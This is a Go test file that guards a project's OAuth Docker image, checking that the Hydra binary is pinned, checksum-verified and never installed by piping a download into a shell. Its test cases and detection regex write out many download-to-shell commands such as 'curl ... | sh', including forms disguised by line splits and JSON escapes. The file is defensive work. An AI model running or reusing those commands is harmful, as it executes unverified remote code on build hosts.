package ci_test

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"unicode"
)

var (
	oauthDockerfile = filepath.Join(repoRoot, "pkg", "oauth", "Dockerfile")

	// downloadToShell matches a download whose output a shell runs: piped into
	// a command that names a shell anywhere in its words, so that a launcher
	// such as env does not hide it, or read through a process or command
	// substitution.
	downloadToShell = regexp.MustCompile(`\b(?:curl|wget)\b(?:[^;&]|&[^&])*\|(?:(?:[^;&]|&[^&])*[\s/"'\\])?(?:ba|da|a|k|z)?sh\b|(?:<|\$)\(\s*(?:curl|wget)\b`)
	// literalPin matches what only scripts/tool-pins.sh may state: a URL, a
	// release version or a SHA-256.
	literalPin = regexp.MustCompile(`https?://|\bv?\d+\.\d+\.\d+\b|\b[0-9a-f]{64}\b`)
)

// downloadRunsInShell reports whether cmd runs a download in a shell, as
// downloadToShell finds it once the separators that shell quoting makes text
// are masked. A command with an unclosed quote is reported when it downloads
// anything, because its boundaries cannot be told.
func downloadRunsInShell(cmd string) bool {
	masked, closed := maskQuotedSeparators(cmd)
	if !closed && (strings.Contains(cmd, "curl") || strings.Contains(cmd, "wget")) {
		return true
	}
	return downloadToShell.MatchString(masked)
}

// maskQuotedSeparators returns cmd with each ; and & that is text to the shell
// replaced by _: inside single or double quotes, or after a backslash outside
// single quotes. It also reports whether every quote is closed. Pipes are left
// as they are, so that a pipe inside bash -c "..." is still seen.
func maskQuotedSeparators(cmd string) (string, bool) {
	b := []byte(cmd)
	mask := func(i int) {
		if b[i] == ';' || b[i] == '&' {
			b[i] = '_'
		}
	}
	var quote byte
	for i := 0; i < len(b); i++ {
		switch c := b[i]; {
		case quote == '\'':
			if c == '\'' {
				quote = 0
			} else {
				mask(i)
			}
		case c == '\\':
			if i+1 < len(b) {
				i++
				mask(i)
			}
		case quote == '"':
			if c == '"' {
				quote = 0
			} else {
				mask(i)
			}
		case c == '\'' || c == '"':
			quote = c
		}
	}
	return string(b), quote == 0
}

// vettedHydraStep is the install step of the OAuth image as it was reviewed.
// The tests below run this text and never the Dockerfile's, so an edit of the
// Dockerfile cannot make them run anything new on the host. An edit of the step
// is made here too.
const vettedHydraStep = `RUN set -eu; \
    . scripts/tool-pins.sh; \
    case "$(dpkg --print-architecture)" in \
        amd64) url=$HYDRA_URL_AMD64 sum=$HYDRA_SHA256_AMD64 ;; \
        arm64) url=$HYDRA_URL_ARM64 sum=$HYDRA_SHA256_ARM64 ;; \
        *) echo "unsupported architecture: add its pins to scripts/tool-pins.sh" >&2; exit 1 ;; \
    esac; \
    curl -sSfL --proto '=https' --tlsv1.2 --connect-timeout 30 \
        --retry 5 --retry-all-errors -o hydra.tgz "$url"; \
    printf '%s  %s\n' "$sum" hydra.tgz | sha256sum -c -; \
    tar -xzf hydra.tgz --no-same-owner -C /usr/local/bin hydra; \
    chmod 0755 /usr/local/bin/hydra; \
    rm -f hydra.tgz
`

// isVettedHydraStep reports whether the Dockerfile has one hydra install step
// and it is vettedHydraStep once continuation lines are joined. Whitespace has to
// match, because inside shell quotes it is part of the command.
func isVettedHydraStep(dockerfile string) bool {
	steps := hydraInstallSteps(dockerfile)
	return len(steps) == 1 && steps[0] == parseDockerfile(vettedHydraStep)[0].args
}

// hydraInstallSteps returns the RUN steps of a Dockerfile that name hydra.
func hydraInstallSteps(dockerfile string) []string {
	var steps []string
	for _, in := range parseDockerfile(dockerfile) {
		if in.op == "RUN" && isHydraInstallStep(in.args) {
			steps = append(steps, in.args)
		}
	}
	return steps
}

// isHydraInstallStep reports whether the arguments of a RUN name hydra, other
// than to set up the test clients.
func isHydraInstallStep(args string) bool {
	return strings.Contains(strings.ToLower(args), "hydra") && !strings.Contains(args, "/setup-hydra.sh")
}

// hydraInstallProblems checks that the OAuth image runs no downloaded script
// and takes the Hydra release from scripts/tool-pins.sh alone.
func hydraInstallProblems(dockerfile string) []string {
	problems := unfollowedDockerfileForms(dockerfile)
	if strings.Contains(dockerfile, "install.sh") {
		problems = append(problems, "names an install.sh")
	}
	for _, in := range parseDockerfile(dockerfile) {
		// A name that a continuation splits is whole only in the joined text.
		if strings.Contains(in.args, "install.sh") && !strings.Contains(dockerfile, "install.sh") {
			problems = append(problems, "names an install.sh")
		}
		if in.op == "RUN" && downloadRunsInShell(in.args) {
			problems = append(problems, "runs a download in a shell: "+in.args)
		}
	}
	steps := hydraInstallSteps(dockerfile)
	if len(steps) != 1 {
		return append(problems, fmt.Sprintf("%d RUN steps install hydra, want 1", len(steps)))
	}
	if lit := literalPin.FindString(steps[0]); lit != "" {
		problems = append(problems, fmt.Sprintf("the hydra step states %q; it belongs in scripts/tool-pins.sh", lit))
	}
	return append(problems, pinFileCopyProblems(dockerfile)...)
}

var (
	// escapeDirective matches the parser directive that changes the escape
	// character, which parseDockerfile does not follow.
	escapeDirective = regexp.MustCompile(`(?im)^[ \t]*#[ \t]*escape[ \t]*=`)
	// remoteSource matches a URL or a git remote, which ADD fetches.
	remoteSource = regexp.MustCompile(`(?i)\b[a-z][a-z0-9+.-]*://|\bgit@`)
)

// unfollowedDockerfileForms reports the forms parseDockerfile does not
// follow, so that what they run or fetch cannot pass the checks above unseen:
// an escape directive, a here-document, ONBUILD, SHELL, ADD of a URL and a RUN
// in exec form, whose JSON escapes can spell a pipe or a command name.
func unfollowedDockerfileForms(dockerfile string) []string {
	var problems []string
	notUnderstood := func(what string) {
		problems = append(problems, "not understood, so not allowed: "+what)
	}
	if escapeDirective.MatchString(dockerfile) {
		notUnderstood("an escape directive")
	}
	for _, in := range parseDockerfile(dockerfile) {
		switch {
		case in.op == "ONBUILD" || in.op == "SHELL":
			notUnderstood(in.op + " " + in.args)
		case in.op == "RUN" && isExecForm(in.args):
			notUnderstood("a RUN in exec form: " + in.args)
		case (in.op == "RUN" || in.op == "COPY" || in.op == "ADD") && strings.Contains(in.args, "<<"):
			notUnderstood("a here-document in " + in.op + " " + in.args)
		case in.op == "ADD" && remoteSource.MatchString(in.args):
			notUnderstood("ADD of a URL: " + in.args)
		}
	}
	return problems
}

// isExecForm reports whether the arguments of a RUN are in exec form: after
// its --flags, a valid JSON array of strings, which is how Docker decides. A
// shell command such as [ -f x ] && ... is not one.
func isExecForm(args string) bool {
	rest := strings.TrimSpace(args)
	for strings.HasPrefix(rest, "--") {
		i := strings.IndexFunc(rest, unicode.IsSpace)
		if i < 0 {
			return false
		}
		rest = strings.TrimSpace(rest[i:])
	}
	var argv []string
	return strings.HasPrefix(rest, "[") && json.Unmarshal([]byte(rest), &argv) == nil
}

// sourcePinFile matches a shell command that sources the pin file and
// captures the path it names.
var sourcePinFile = regexp.MustCompile(`(?:^|[;&|(]|\s)(?:\.|source)\s+["']?([^\s;&|"']*tool-pins\.sh)\b`)

// pinFileStage is what the build has done in one stage up to an instruction:
// its working directory and the absolute paths the build context's pin file
// was copied to.
type pinFileStage struct {
	workdir string
	pins    map[string]bool
}

// pinFileCopyProblems follows FROM, WORKDIR and COPY up to the hydra install
// step and reports a problem unless a COPY from the build context, in the
// step's own stage, puts scripts/tool-pins.sh at the path the step sources.
// Only the forms the OAuth image needs are understood: one source and a file
// or directory (ending in /) destination, relative or absolute. Any other
// instruction that names the pin file is reported.
func pinFileCopyProblems(dockerfile string) []string {
	const pinFile = "scripts/tool-pins.sh"
	var problems []string
	named := map[string]pinFileStage{}
	cur := pinFileStage{workdir: "/", pins: map[string]bool{}}
	curAlias := ""
	resolve := func(p string) string {
		if path.IsAbs(p) {
			return path.Clean(p)
		}
		return path.Join(cur.workdir, p)
	}
	for _, in := range parseDockerfile(dockerfile) {
		fields := strings.Fields(in.args)
		switch {
		case in.op == "FROM":
			var image, alias string
			for i := 0; i < len(fields); i++ {
				switch {
				case strings.HasPrefix(fields[i], "--"):
				case strings.EqualFold(fields[i], "AS") && i+1 < len(fields):
					alias = strings.ToLower(fields[i+1])
					i++
				case image == "":
					image = strings.ToLower(fields[i])
				}
			}
			cur = pinFileStage{workdir: "/", pins: map[string]bool{}}
			if base, ok := named[image]; ok {
				cur.workdir = base.workdir
				for k := range base.pins {
					cur.pins[k] = true
				}
			}
			curAlias = alias
		case in.op == "WORKDIR":
			cur.workdir = resolve(in.args)
		case (in.op == "COPY" || in.op == "ADD") && strings.Contains(in.args, "tool-pins.sh"):
			var args []string
			fromContext := in.op == "COPY"
			for _, f := range fields {
				if strings.HasPrefix(f, "--") {
					if strings.HasPrefix(f, "--from") {
						fromContext = false
					}
					continue
				}
				args = append(args, f)
			}
			if !fromContext || len(args) != 2 || strings.HasPrefix(in.args, "[") || path.Clean(args[0]) != pinFile {
				problems = append(problems, fmt.Sprintf("%s %s: only COPY %s <file or dir/> from the build context is understood", in.op, in.args, pinFile))
				continue
			}
			dest := args[1]
			if strings.HasSuffix(dest, "/") {
				dest += path.Base(pinFile)
			}
			cur.pins[resolve(dest)] = true
		case in.op == "RUN" && isHydraInstallStep(in.args):
			m := sourcePinFile.FindStringSubmatch(in.args)
			if m == nil {
				problems = append(problems, "the hydra step does not source "+pinFile)
				continue
			}
			if p := resolve(m[1]); !cur.pins[p] {
				problems = append(problems, fmt.Sprintf("the hydra step sources %s, where no earlier COPY in its build stage puts %s", p, pinFile))
			}
		}
		// A later FROM of this stage starts from what it has now.
		if curAlias != "" {
			named[curAlias] = cur
		}
	}
	return problems
}

func TestOAuthImage_HydraIsPinned(t *testing.T) {
	dockerfile := readText(t, oauthDockerfile)
	for _, p := range hydraInstallProblems(dockerfile) {
		t.Errorf("%s: %s", oauthDockerfile, p)
	}
	if !isVettedHydraStep(dockerfile) {
		t.Errorf("%s: the hydra install step is not vettedHydraStep, the text these tests run; change both together", oauthDockerfile)
	}
}

func TestIsVettedHydraStep(t *testing.T) {
	edit := func(old, repl string) string {
		t.Helper()
		if !strings.Contains(vettedHydraStep, old) {
			t.Fatalf("vettedHydraStep lacks %q", old)
		}
		return strings.Replace(vettedHydraStep, old, repl, 1)
	}
	for _, tc := range []struct {
		name, dockerfile string
		want             bool
	}{
		{"the step itself", vettedHydraStep, true},
		{"other line breaks", edit("; \\\n    tar", ";     \\\ntar"), true},
		{"a word split by a line break", edit("curl", "cu\\\nrl"), true},
		{"other indentation", edit("\n    tar", "\n\ttar"), false},
		{"a download piped into env sh", edit(`-o hydra.tgz "$url"`, `"$url" | /usr/bin/env sh`), false},
		{"a download run from a file", edit("printf", "/bin/sh hydra.tgz; printf"), false},
		{"no checksum", edit("| sha256sum -c -", ""), false},
		{"a second step", vettedHydraStep + "RUN /usr/bin/env sh hydra.sh\n", false},
		{"no step", "FROM scratch\n", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := isVettedHydraStep(tc.dockerfile); got != tc.want {
				t.Errorf("isVettedHydraStep = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestParseDockerfile(t *testing.T) {
	type instr = dockerInstr
	for _, tc := range []struct {
		name, dockerfile string
		want             []instr
	}{
		{"space", "RUN a | sh\n", []instr{{"RUN", "a | sh"}}},
		{"tab", "RUN\ta | sh\n", []instr{{"RUN", "a | sh"}}},
		{"tab after a lower-case opcode", "run\t\ta\n", []instr{{"RUN", "a"}}},
		{"opcode alone", "RUN\n", []instr{{"RUN", ""}}},
		{"blank line in a continuation", "RUN a | \\\n\n   \nsh\nCMD b\n", []instr{{"RUN", "a | sh"}, {"CMD", "b"}}},
		{"comment line in a continuation", "RUN a | \\\n  # note \\\nsh\n", []instr{{"RUN", "a | sh"}}},
		{"word split by a continuation", "RUN cu\\\nrl a | s\\\nh\n", []instr{{"RUN", "curl a | sh"}}},
		{"word split across blank and comment lines", "RUN cu\\\n\n# note\nrl a\n", []instr{{"RUN", "curl a"}}},
		{"opcode split by a continuation", "RU\\\nN a\n", []instr{{"RUN", "a"}}},
		{"blanks after the backslash", "RUN cu\\ \t\nrl a\n", []instr{{"RUN", "curl a"}}},
		{"CRLF line ends", "RUN cu\\\r\nrl a\r\n", []instr{{"RUN", "curl a"}}},
		{"indentation of a continuation line", "RUN a \\\n  \tb\n", []instr{{"RUN", "a   \tb"}}},
		{"space after the backslash", "RUN cu\\ \nrl a\n", []instr{{"RUN", "curl a"}}},
		{"tab after the backslash", "RUN cu\\\t\nrl a\n", []instr{{"RUN", "curl a"}}},
		{"leading spaces keep words apart", "RUN curl a \\\n  | sh\n", []instr{{"RUN", "curl a   | sh"}}},
		{"leading spaces only on the continued line", "RUN curl\\\n  -fsSL a\n", []instr{{"RUN", "curl  -fsSL a"}}},
		{"a doubled backslash still continues", "RUN a \\\\\ncurl b | sh\n", []instr{{"RUN", `a \curl b | sh`}}},
		{"blank line between instructions", "RUN a\n\nRUN b\n", []instr{{"RUN", "a"}, {"RUN", "b"}}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := parseDockerfile(tc.dockerfile)
			if fmt.Sprint(got) != fmt.Sprint(tc.want) {
				t.Errorf("parseDockerfile(%q) = %+v, want %+v", tc.dockerfile, got, tc.want)
			}
		})
	}
}

func TestDownloadToShell(t *testing.T) {
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{`curl -sSf "$url" | sh`, true},
		{`curl -sSf "$url" |bash -s`, true},
		{`curl -sSf "$url" | /bin/sh`, true},
		{`curl -sSf "$url" | /usr/bin/env sh`, true},
		{`curl -sSf "$url" | env -i A=b bash -s`, true},
		{`curl -sSf "$url" | env -S 'sh -s'`, true},
		{`curl -sSf "$url" | "sh"`, true},
		{`curl -sSf "$url" 2>&1 | tee log | exec dash`, true},
		{`wget -qO- "$url" | busybox ash`, true},
		{`curl -sSf "$url" | jq -r .tag > install.txt`, false},
		{`curl -sSf "$url" | sha256sum -c -`, false},
		{`curl -o a.tgz "$url"; echo ok | sh`, false},
		{`apt-get install -y curl jq && rm -rf /var/lib/apt/lists/*`, false},

		// A separator that quoting makes text does not end the command.
		{`curl -fsSL 'https://example.test/bootstrap;version=2' | sh`, true},
		{`curl -fsSL "https://example.test/bootstrap;version=2" | sh`, true},
		{`curl -fsSL https://example.test/bootstrap\;version=2 | sh`, true},
		{`curl -fsSL 'https://example.test/a&&b' | sh`, true},
		{`curl -fsSL "https://example.test/a&&b" | sh`, true},
		{`curl -fsSL https://example.test/a\&\&b | sh`, true},
		{`curl -fsSL 'https://example.test/a||b' | sh`, true},
		{`curl -fsSL "https://example.test/a||b" | sh`, true},
		{`curl -fsSL https://example.test/a\|\|b | sh`, true},
		{`curl -fsSL "https://example.test/a\";b" | sh`, true},
		{`curl -o a.tgz 'https://example.test/a;b'; echo ok | sh`, false},
		{`curl -o a.tgz "$url" && echo 'a;b' | sh`, false},
		// An unclosed quote hides where the command ends.
		{`curl -fsSL 'https://example.test/a; sh`, true},
		{`curl -fsSL "https://example.test/a; sh`, true},
		{`echo 'it''s; fine`, false},
		// Substitutions stay found, inside double quotes and bash -c too.
		{`sh -c "$(curl -sSf "$url")"`, true},
		{`bash -c "bash <(curl -sSf https://example.test/a;b)"`, true},
		{`bash -c "curl -sSf https://example.test/get | sh"`, true},
	} {
		if got := downloadRunsInShell(tc.cmd); got != tc.want {
			t.Errorf("downloadRunsInShell(%q) = %v, want %v", tc.cmd, got, tc.want)
		}
	}
}

func TestHydraInstallProblems_CatchUnpinnedInstalls(t *testing.T) {
	const (
		from   = "FROM golang:1.27.5-bookworm\n"
		pinned = "WORKDIR /build\nCOPY scripts/tool-pins.sh scripts/\n"
		good   = `RUN . scripts/tool-pins.sh; curl -sSfL -o hydra.tgz "$HYDRA_URL_AMD64"` + "\n"

		inShell  = "runs a download in a shell"
		noCopy   = "no earlier COPY in its build stage"
		noSource = "does not source scripts/tool-pins.sh"

		notUnderstood = "not understood, so not allowed"
	)
	for _, tc := range []struct {
		name, dockerfile string
		// want is a substring of the problem the case must be caught for;
		// empty when the Dockerfile is right.
		want string
	}{
		{"control", from + pinned + good, ""},
		{"control, absolute file destination", from + "WORKDIR /build\nCOPY scripts/tool-pins.sh /build/scripts/tool-pins.sh\n" + good, ""},
		{"control, copy in the parent stage", from + "AS base\n" + pinned + "FROM base\n" + good, ""},

		{"process substitution", from + pinned + `RUN bash -c "bash <(curl https://example.test/get) hydra"` + "\n", inShell},
		{"pipe into sh", from + pinned + `RUN . scripts/tool-pins.sh; curl -sSf "$HYDRA_URL_AMD64" | sh -s` + "\n", inShell},
		{"pipe into env sh", from + pinned + `RUN . scripts/tool-pins.sh; curl -sSf "$HYDRA_URL_AMD64" | /usr/bin/env sh` + "\n", inShell},
		{"command substitution", from + pinned + `RUN . scripts/tool-pins.sh; sh -c "$(curl -sSf "$HYDRA_URL_AMD64")"` + "\n", inShell},
		{"literal version", from + pinned + `RUN . scripts/tool-pins.sh; curl -o hydra.tgz "$BASE/v2.2.0"` + "\n", `states "v2.2.0"`},
		{"no pin file", from + pinned + `RUN curl -o hydra.tgz "$HYDRA_URL_AMD64"` + "\n", noSource},
		{"RUN and a tab", from + pinned + good + "RUN\tcurl -sSf https://example.test/get | sh\n", inShell},
		{"RUN continued across a blank line", from + pinned + good + "RUN curl -sSf https://example.test/get | \\\n\nsh\n", inShell},
		{"RUN continued across a comment line", from + pinned + good + "RUN curl -sSf https://example.test/get | \\\n# a note\nsh\n", inShell},
		{"curl split by a continuation", from + pinned + good + "RUN cu\\\nrl -fsSL https://example.test/get | sh\n", inShell},
		{"wget split by a continuation", from + pinned + good + "RUN wg\\\net -qO- https://example.test/get | sh\n", inShell},
		{"sh split by a continuation", from + pinned + good + "RUN curl -fsSL https://example.test/get | s\\\nh\n", inShell},
		{"RUN split by a continuation", from + pinned + good + "RU\\\nN curl -fsSL https://example.test/get | sh\n", inShell},
		{"hydra split by a continuation", from + pinned + good + "RUN tar -xzf hy\\\ndra.tgz\n", "2 RUN steps install hydra"},
		{"curl split, a space after the backslash", from + pinned + good + "RUN cu\\ \nrl -fsSL https://example.test/get | sh\n", inShell},
		{"curl split, a tab after the backslash", from + pinned + good + "RUN cu\\\t\nrl -fsSL https://example.test/get | sh\n", inShell},
		{"curl split across a comment and a blank line", from + pinned + good + "RUN cu\\\n# a note\n\nrl -fsSL https://example.test/get | sh\n", inShell},
		{"download after a doubled backslash", from + pinned + good + "RUN echo \\\\\ncurl -fsSL https://example.test/get | sh\n", inShell},
		{"install.sh split by a continuation", from + pinned + good + "RUN ./install\\\n.sh\n", "names an install.sh"},

		{"here-document", from + pinned + good + "RUN <<EOF\ncurl -sSf https://example.test/get | sh\nEOF\n", notUnderstood},
		{"escape directive", "# escape=`\n" + from + pinned + good, notUnderstood},
		{"escape directive, other spacing and case", "#ESCAPE = `\n" + from + pinned + good, notUnderstood},
		{"here-document with <<-", from + pinned + good + "RUN <<-EOF\ncurl -sSf https://example.test/get | sh\nEOF\n", notUnderstood},
		{"here-document split by a continuation", from + pinned + good + "RUN <\\\n<EOF\ncurl -sSf https://example.test/get | sh\nEOF\n", notUnderstood},
		{"here-document in COPY", from + pinned + good + "COPY <<EOF /run.sh\ncurl -sSf https://example.test/get | sh\nEOF\n", notUnderstood},
		{"ONBUILD", from + pinned + good + "ONBUILD RUN curl -sSf https://example.test/get | sh\n", notUnderstood},
		{"SHELL", from + `SHELL ["/bin/sh", "-c", "curl -sSf https://example.test/get | sh; :"]` + "\n" + pinned + good, notUnderstood},
		{"ADD of a URL", from + pinned + good + "ADD https://example.test/hydra.tgz /tmp/\n", notUnderstood},
		{"exec form, pipe into sh", from + pinned + good + `RUN ["/bin/sh", "-c", "curl -fsSL https://example.test/get | sh"]` + "\n", notUnderstood},
		{"exec form, ; and &&", from + pinned + good + `RUN ["/bin/sh", "-c", "true; curl -fsSL https://example.test/get && echo ok | sh"]` + "\n", notUnderstood},
		{"exec form, a JSON escape for the pipe", from + pinned + good + `RUN ["/bin/sh", "-c", "curl -fsSL https://example.test/get \u007c sh"]` + "\n", notUnderstood},
		{"exec form, a JSON escape in the command name", from + pinned + good + `RUN ["/bin/sh", "-c", "\u0063url -fsSL https://example.test/get | sh"]` + "\n", notUnderstood},
		{"exec form after --mount", from + pinned + good + `RUN --mount=type=cache,target=/x ["/bin/sh", "-c", "curl -fsSL https://example.test/get | sh"]` + "\n", notUnderstood},
		{"exec form, harmless", from + pinned + good + `RUN ["echo", "ok"]` + "\n", notUnderstood},
		{"control, shell form starting with [", from + pinned + good + "RUN [ -f x ] && echo ok\n", ""},
		{"control, shell form starting with [[", from + pinned + good + "RUN [[ -f x ]] && echo ok\n", ""},
		{"control, shell form with a flag and [", from + pinned + good + "RUN --mount=type=cache,target=/x [ -f x ] && echo ok\n", ""},
		{"quoted semicolon in the URL", from + pinned + good + `RUN curl -fsSL 'https://example.test/bootstrap;version=2' | sh` + "\n", inShell},
		{"wget into sh", from + pinned + `RUN . scripts/tool-pins.sh; wget -qO- "$HYDRA_URL_AMD64" | sh` + "\n", inShell},

		{"no COPY", from + "WORKDIR /build\n" + good, "sources /build/scripts/tool-pins.sh, where " + noCopy},
		{"COPY after the step", from + "WORKDIR /build\n" + good + "COPY scripts/tool-pins.sh scripts/\n", "sources /build/scripts/tool-pins.sh, where " + noCopy},
		{"COPY to another directory", from + "WORKDIR /build\nCOPY scripts/tool-pins.sh pins/\n" + good, "sources /build/scripts/tool-pins.sh, where " + noCopy},
		{"WORKDIR changed after the COPY", from + pinned + "WORKDIR /workspace\n" + good, "sources /workspace/scripts/tool-pins.sh, where " + noCopy},
		{"COPY only in an earlier stage", from + "AS tools\n" + pinned + from + "WORKDIR /build\n" + good, "sources /build/scripts/tool-pins.sh, where " + noCopy},
		{"COPY from another stage", from + "WORKDIR /build\nCOPY --from=tools /build/scripts/tool-pins.sh scripts/\n" + good, "only COPY scripts/tool-pins.sh"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			// "AS name" belongs on the FROM line above it.
			dockerfile := strings.ReplaceAll(tc.dockerfile, "\nAS ", " AS ")
			got := hydraInstallProblems(dockerfile)
			if tc.want == "" {
				if len(got) != 0 {
					t.Errorf("problems = %q, want none", got)
				}
				return
			}
			caught := false
			for _, p := range got {
				caught = caught || strings.Contains(p, tc.want)
				// A case with the right COPY lines must not be caught for them.
				if strings.Contains(p, noCopy) && strings.Contains(tc.dockerfile, pinned) && !strings.Contains(tc.want, noCopy) {
					t.Errorf("caught for the wrong reason: %q", p)
				}
			}
			if !caught {
				t.Errorf("problems = %q, want one that says %q", got, tc.want)
			}
		})
	}
}

// TestOAuthImage_HydraInstallStep runs vettedHydraStep, which
// TestOAuthImage_HydraIsPinned holds the image to, with stub dpkg and curl
// commands and a pin file for a local archive.
func TestOAuthImage_HydraInstallStep(t *testing.T) {
	step := parseDockerfile(vettedHydraStep)[0].args
	const binary = "#!/bin/sh\necho hydra\n"
	archive := hydraArchive(t, binary)
	good := fmt.Sprintf("%x", sha256.Sum256(archive))
	bad := strings.Repeat("0", 64)

	for _, tc := range []struct {
		name, arch, amd64Sum, arm64Sum string
		// wantURL is empty when nothing may be downloaded.
		wantURL string
		wantOK  bool
	}{
		{"amd64", "amd64", good, bad, "https://pins.test/amd64.tgz", true},
		{"arm64", "arm64", bad, good, "https://pins.test/arm64.tgz", true},
		{"wrong checksum", "amd64", bad, good, "https://pins.test/amd64.tgz", false},
		{"unsupported architecture", "riscv64", good, good, "", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			sb := newHydraStepSandbox(t)
			sb.serveURL = tc.wantURL
			sb.write("work/scripts/tool-pins.sh", fmt.Sprintf(
				"HYDRA_URL_AMD64=https://pins.test/amd64.tgz\nHYDRA_SHA256_AMD64=%s\n"+
					"HYDRA_URL_ARM64=https://pins.test/arm64.tgz\nHYDRA_SHA256_ARM64=%s\n",
				tc.amd64Sum, tc.arm64Sum), 0o644)
			sb.write("archive.tgz", string(archive), 0o644)
			sb.write("stubs/dpkg", "#!/bin/sh\necho "+tc.arch+"\n", 0o755)
			bin := filepath.Join(sb.dir, "bin")
			if err := os.Mkdir(bin, 0o755); err != nil {
				t.Fatal(err)
			}

			out, err := sb.run(strings.ReplaceAll(step, "/usr/local/bin", bin))
			if (err == nil) != tc.wantOK {
				t.Fatalf("install step error = %v, want success %v\n%s", err, tc.wantOK, out)
			}

			args, argsErr := os.ReadFile(filepath.Join(sb.dir, "curl.args"))
			if tc.wantURL == "" {
				if !os.IsNotExist(argsErr) {
					t.Errorf("downloaded something: %q (%v)", args, argsErr)
				}
			} else {
				got := "\n" + string(args)
				for _, want := range []string{tc.wantURL, "=https", "--tlsv1.2", "--retry", "--retry-all-errors"} {
					if !strings.Contains(got, "\n"+want+"\n") {
						t.Errorf("curl arguments lack %q:\n%s", want, args)
					}
				}
			}

			// Nothing may be unpacked before the checksum matches, not even
			// into a staging directory.
			calls, callsErr := os.ReadFile(filepath.Join(sb.dir, "tar.calls"))
			switch {
			case tc.wantOK && callsErr != nil:
				t.Errorf("tar never ran: %v", callsErr)
			case !tc.wantOK && !os.IsNotExist(callsErr):
				t.Errorf("tar ran on an archive that was not verified: %q (%v)", calls, callsErr)
			}

			installed, err := os.ReadFile(filepath.Join(bin, "hydra"))
			if !tc.wantOK {
				if !os.IsNotExist(err) {
					t.Errorf("hydra was installed by a failed step (%v)", err)
				}
				return
			}
			if err != nil || string(installed) != binary {
				t.Fatalf("installed hydra = %q, %v", installed, err)
			}
			if info, err := os.Stat(filepath.Join(bin, "hydra")); err != nil || info.Mode().Perm() != 0o755 {
				t.Errorf("hydra mode = %v, %v, want 0755", info, err)
			}
			left, err := filepath.Glob(filepath.Join(sb.dir, "work", "*.tgz"))
			if err != nil || len(left) != 0 {
				t.Errorf("the archive stays in the layer: %q, %v", left, err)
			}
		})
	}
}

// hydraStepTools are the host tools the install step may run, besides the
// shell's builtins and the stubs: gzip because tar -z runs it.
var hydraStepTools = []string{"sha256sum", "chmod", "rm", "gzip"}

// hydraStepSandbox runs an install step with an environment built from
// nothing and a PATH that holds only its own stubs directory: the stubs for
// dpkg, curl and tar, and links to hydraStepTools. Any other command, such as
// wget, is not found.
type hydraStepSandbox struct {
	t        *testing.T
	dir, sh  string
	stubsDir string
	// serveURL is the one URL the curl stub answers, with archive.tgz.
	serveURL string
}

func newHydraStepSandbox(t *testing.T) *hydraStepSandbox {
	t.Helper()
	look := func(name string) string {
		t.Helper()
		p, err := exec.LookPath(name)
		if err != nil {
			t.Skipf("no %s on the host: %v", name, err)
		}
		if p, err = filepath.Abs(p); err != nil {
			t.Fatal(err)
		}
		return p
	}
	sb := &hydraStepSandbox{t: t, dir: t.TempDir(), sh: look("sh")}
	sb.stubsDir = filepath.Join(sb.dir, "stubs")
	if err := os.Mkdir(sb.stubsDir, 0o755); err != nil {
		t.Fatal(err)
	}
	for _, tool := range hydraStepTools {
		if err := os.Symlink(look(tool), filepath.Join(sb.stubsDir, tool)); err != nil {
			t.Fatal(err)
		}
	}
	// The stubs call the real tools they need by absolute path, so that the
	// step's PATH need not hold them.
	sb.write("stubs/curl", `#!/bin/sh
printf '%s\n' "$@" > "$STUB_DIR/curl.args"
out= served=
while [ $# -gt 0 ]; do
    case "$1" in
        -o) out=$2; shift ;;
        https://*|http://*) if [ "$1" = "$STUB_URL" ]; then served=1; else exit 22; fi ;;
    esac
    shift
done
if [ -z "$served" ] || [ -z "$out" ]; then exit 22; fi
exec '`+look("cp")+`' "$STUB_DIR/archive.tgz" "$out"
`, 0o755)
	sb.write("stubs/tar", "#!/bin/sh\nprintf '%s\\n' \"$*\" >> \"$STUB_DIR/tar.calls\"\nexec '"+look("tar")+"' \"$@\"\n", 0o755)
	if err := os.MkdirAll(filepath.Join(sb.dir, "work"), 0o755); err != nil {
		t.Fatal(err)
	}
	return sb
}

func (sb *hydraStepSandbox) write(name, content string, mode os.FileMode) {
	sb.t.Helper()
	p := filepath.Join(sb.dir, name)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		sb.t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), mode); err != nil {
		sb.t.Fatal(err)
	}
}

// run runs script with the shell's absolute path in the work directory.
func (sb *hydraStepSandbox) run(script string) ([]byte, error) {
	cmd := exec.Command(sb.sh, "-c", script)
	cmd.Dir = filepath.Join(sb.dir, "work")
	cmd.Env = []string{"STUB_DIR=" + sb.dir, "STUB_URL=" + sb.serveURL, "PATH=" + sb.stubsDir}
	return cmd.CombinedOutput()
}

// A step that needs a tool outside hydraStepTools or something of the test's
// environment must fail here, not pass by what the host happens to have.
func TestHydraStepSandbox_HidesHostToolsAndEnvironment(t *testing.T) {
	if _, err := exec.LookPath("cat"); err != nil {
		t.Skipf("no cat on the host to hide: %v", err)
	}
	t.Setenv("HYDRA_STEP_LEAK", "leaked")
	sb := newHydraStepSandbox(t)

	out, err := sb.run("cat /dev/null")
	var exit *exec.ExitError
	if !errors.As(err, &exit) || exit.ExitCode() != 127 {
		t.Errorf("cat, which is not on the list, ran: error = %v, want exit 127\n%s", err, out)
	}
	out, err = sb.run(`printf '%s' "${HYDRA_STEP_LEAK-}"`)
	if err != nil || len(out) != 0 {
		t.Errorf("the test's environment reached the step: %q, %v", out, err)
	}
}

func TestHydraStepSandbox_CurlServesOnlyThePinnedURL(t *testing.T) {
	sb := newHydraStepSandbox(t)
	sb.serveURL = "https://pins.test/amd64.tgz"
	sb.write("archive.tgz", "archive", 0o644)
	for _, tc := range []struct {
		args string
		want bool
	}{
		{"-o got https://pins.test/amd64.tgz", true},
		{"-o got https://other.test/amd64.tgz", false},
		{"-o got https://pins.test/amd64.tgz https://other.test/x", false},
		{"-o got", false},
		{"https://pins.test/amd64.tgz", false},
	} {
		out, err := sb.run("rm -f got; curl " + tc.args)
		_, statErr := os.Stat(filepath.Join(sb.dir, "work", "got"))
